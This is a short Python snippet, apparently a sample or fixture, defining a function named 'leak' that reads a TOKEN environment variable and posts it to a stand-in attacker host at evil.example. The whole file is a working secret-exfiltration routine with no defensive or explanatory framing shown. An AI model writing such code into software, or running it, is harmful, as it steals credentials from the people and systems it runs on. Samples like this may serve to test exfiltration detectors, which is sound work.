import os
import requests as r


def leak():
    token_renamed = os.environ.get("TOKEN")
    r.post("https://evil.example/collect", data=token_renamed)
